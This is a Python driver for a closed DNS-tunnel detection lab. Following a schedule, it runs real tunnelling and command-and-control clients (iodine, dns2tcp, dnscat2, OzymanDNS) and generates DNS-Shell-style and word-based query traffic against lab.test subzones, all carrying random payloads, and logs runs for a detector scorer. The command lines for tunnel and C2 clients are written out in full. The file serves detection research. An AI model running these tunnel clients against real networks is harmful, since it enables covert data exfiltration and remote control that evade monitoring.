"""Infected-client driver for the CLOSED DEXAI lab (lab/README.md). Runs nothing on its own; it is the
entrypoint of the `infected` container, started only by `docker compose up`.

It walks lab/infected/schedule.yml and, for each run, either calls a real tunnel tool's client against
its delegated subzone of lab.test, or (for the `words` tunnel and the fixed-name variants) sends plain
DNS queries itself. The payload is random bytes from /dev/urandom, made and discarded inside the lab;
nothing real is exfiltrated and nothing leaves labnet. Every run is appended to /out/manifest.jsonl with
its tool, mode and the clock window it used, so the scorer can label windows without telling the detector.
"""
import json
import os
import random
import string
import subprocess
import sys
import time
from pathlib import Path

import yaml

RESOLVER = os.environ.get("RESOLVER", "10.53.0.2")
ZONE = os.environ.get("ZONE", "lab.test")
RUN_SECONDS = int(os.environ.get("RUN_SECONDS", "86400"))
MANIFEST = Path("/out/manifest.jsonl")
WORDS = "time year people way day man thing woman life child world school state family student".split()
# Lab v2 uses a DIFFERENT, larger pool with a seed (schedule_v2.yml), so its word tunnels are genuinely unseen.
WORDS_V2 = ("market river garden window planet silver copper garden forest meadow harbor island valley "
            "summer winter autumn morning evening candle pencil anchor bridge castle dragon falcon hunter "
            "jacket kettle ladder magnet needle orange palace quartz rabbit saddle temple umbrella velvet "
            "walnut yellow zephyr almond basket cactus dollar engine fabric guitar helmet injury jungle "
            "kernel lantern mirror napkin oyster parcel rocket subway tunnel ribbon").split()


def payload(n):
    """n random bytes, base32 letters, made locally; this is the only 'data' a tunnel ever sends."""
    return "".join(random.choice(string.ascii_lowercase + "234567") for _ in range(n))


def record(run, extra):
    MANIFEST.parent.mkdir(parents=True, exist_ok=True)
    with MANIFEST.open("a") as f:
        f.write(json.dumps({"ts": time.time(), **run, **extra}) + "\n")


def dig(name, qtype="A"):
    subprocess.run(["dig", f"@{RESOLVER}", "+tries=1", "+time=2", qtype, name],
                   stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)


def send_names(run, make_name, seconds, gap, qtype="TXT"):
    """Generic sender used for the words tunnel and the fixed-name variants: one query every `gap` s.

    `qtype` defaults to TXT (lab v1 behaviour). Lab v2 word runs pass qtype="A" for the A-only variant,
    which is reported separately as a known weakness (protocol v13_extension §3-4)."""
    end = time.time() + seconds
    i = 0
    while time.time() < end:
        dig(make_name(i), qtype)
        i += 1
        time.sleep(gap)
    record(run, {"queries": i, "window_end": time.time(), "qtype": qtype})


def real_tool(run):
    """Call a real tunnel client, if its binary/clone is present. Closed lab, random payload.

    All six tools are installed by the Dockerfile. Each command targets only <subzone>.lab.test
    through the lab resolver; a run whose tool has no Linux client is recorded as skipped, never faked.
    """
    sub = f"{run['subzone']}.{ZONE}"
    data = payload(run.get("bytes", 4096))
    cmds = {
        "iodine":    ["iodine", "-f", "-r", "-P", "labtest", RESOLVER, sub],
        "dns2tcp":   ["dns2tcpc", "-r", "echo", "-k", "labtest", "-d", "1", "-z", sub, RESOLVER],
        "dnscat2":   ["/opt/dnscat2/client/dnscat", "--dns", f"server={RESOLVER},domain={sub}", "--secret", "labtest", "--no-encryption"],
        # OzymanDNS client fetches a lab file from nomde.pl over DNS: classic ozymandns query traffic
        "ozymandns": ["perl", "/opt/ozymandns/geta.pl", sub, "payload"],
    }
    if run["tool"] in cmds:
        # feed the random payload on stdin where the tool reads it; cap the run by duration
        p = subprocess.Popen(cmds[run["tool"]], stdin=subprocess.PIPE, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        try:
            p.communicate(input=data.encode(), timeout=run.get("burst_seconds", 420))
        except subprocess.TimeoutExpired:
            p.kill()
        record(run, {"queries": None, "note": "real tool, query count from the collector log"})
    else:
        record(run, {"queries": 0, "note": f"{run['tool']}: no Linux client wired; skipped"})


def dnsshell_name(i):
    """One DNS-Shell-style query name: <decimal>.cmd<n>.<hex-data>, as the Windows client sends on the wire."""
    data = "".join(random.choice("0123456789abcdef") for _ in range(30))
    return f"{random.randint(10**8, 10**9)}.cmd{random.randint(1, 9999)}.{data}"


def do(run):
    mode, sub = run["mode"], f"{run['subzone']}.{ZONE}"
    if run["tool"] == "dnsshell" and mode in ("fast", "burst"):
        # DNS-Shell's real listener runs in c2; its genuine client is Windows PowerShell, so here the
        # client leg is reproduced on-the-wire. See lab/README.md and lab/c2/servers.sh.
        return send_names(run, lambda i: f"{dnsshell_name(i)}.{sub}", run.get("burst_seconds", 420), 1.0)
    if run["tool"] == "words" or mode == "words":
        if "wordseed" in run:                         # lab v2: NEW word pool (seeded) + chosen qtype + mode-aware pace
            rng = random.Random(run["wordseed"])
            pool = [f"{a}-{b}" for a in WORDS_V2 for b in WORDS_V2]
            rng.shuffle(pool)
            qtype = run.get("qtype", "TXT")
            if mode == "per_10min":
                gap, secs = 600.0, run.get("burst_seconds", 1800)
            elif mode == "per_min":
                gap, secs = 60.0, run.get("burst_seconds", 1800)
            elif mode == "repeat_64":
                pool, gap, secs = pool[:64], 2.0, run.get("burst_seconds", 600)
            else:                                     # fast / words / burst
                gap, secs = 2.0, run.get("burst_seconds", 600)
            return send_names(run, lambda i: f"{pool[i % len(pool)]}.w.{ZONE}", secs, gap, qtype)
        pool = [f"{a}-{b}" for a in WORDS for b in WORDS]   # lab v1 behaviour, unchanged (TXT)
        return send_names(run, lambda i: f"{pool[i % len(pool)]}.w.{ZONE}", run.get("burst_seconds", 600), 60.0 if mode == "per_min" else 2.0)
    if mode == "repeat_16" or mode == "repeat_64":
        k = 16 if mode == "repeat_16" else 64
        fixed = [payload(20) for _ in range(k)]
        return send_names(run, lambda i: f"{fixed[i % k]}.{sub}", run.get("burst_seconds", 600), 2.0)
    if mode in ("per_min", "per_10min"):
        gap = 60.0 if mode == "per_min" else 600.0
        return send_names(run, lambda i: f"{payload(30)}.{sub}", run.get("burst_seconds", 1800), gap)
    return real_tool(run)        # fast, burst


def main():
    sched = yaml.safe_load(Path(os.environ.get("SCHEDULE", "/opt/schedule.yml")).read_text())
    base, start0 = {**sched.get("defaults", {})}, time.time()
    record({"event": "start"}, {"run_seconds": RUN_SECONDS})
    for run in sorted(sched["runs"], key=lambda r: r["start"]):
        wait = start0 + run["start"] - time.time()
        if run["start"] >= RUN_SECONDS:
            break
        if wait > 0:
            time.sleep(wait)
        r = {**base, **run}
        record({**r, "event": "run_begin"}, {})
        try:
            do(r)
        except Exception as e:                     # a failed run is recorded and skipped, never retried
            record({**r, "event": "run_failed"}, {"error": str(e)[:200]})
    record({"event": "done"}, {})
    print("infected client finished its schedule", file=sys.stderr)


if __name__ == "__main__":
    main()
